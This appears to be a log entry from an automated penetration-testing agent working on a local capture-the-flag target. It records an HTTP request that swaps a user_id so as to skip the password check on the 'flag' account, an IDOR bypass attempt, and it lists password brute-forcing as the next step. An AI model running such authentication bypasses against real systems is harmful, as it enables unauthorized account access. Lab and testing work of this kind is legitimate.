# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用test用户密码配合flag用户名但将user_id改为10032测试IDOR绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 检查是否因user_id与已认证会话匹配而跳过flag账户密码校验","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-UserId: 10032\nContent-Type: application/x-www-form-urlencoded","method":"POST","post-params":"username=flag\u0026password=test\u0026user_id=10032","redirect-times":5,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/password/flag"},"human_readable_thought":"用test用户密码配合flag用户名但将user_id改为10032测试IDOR绕过","identifier":"idor_flag_user_id_swap","next_movements":[{"id":"flag_password_brute","op":"doing"}]}
```

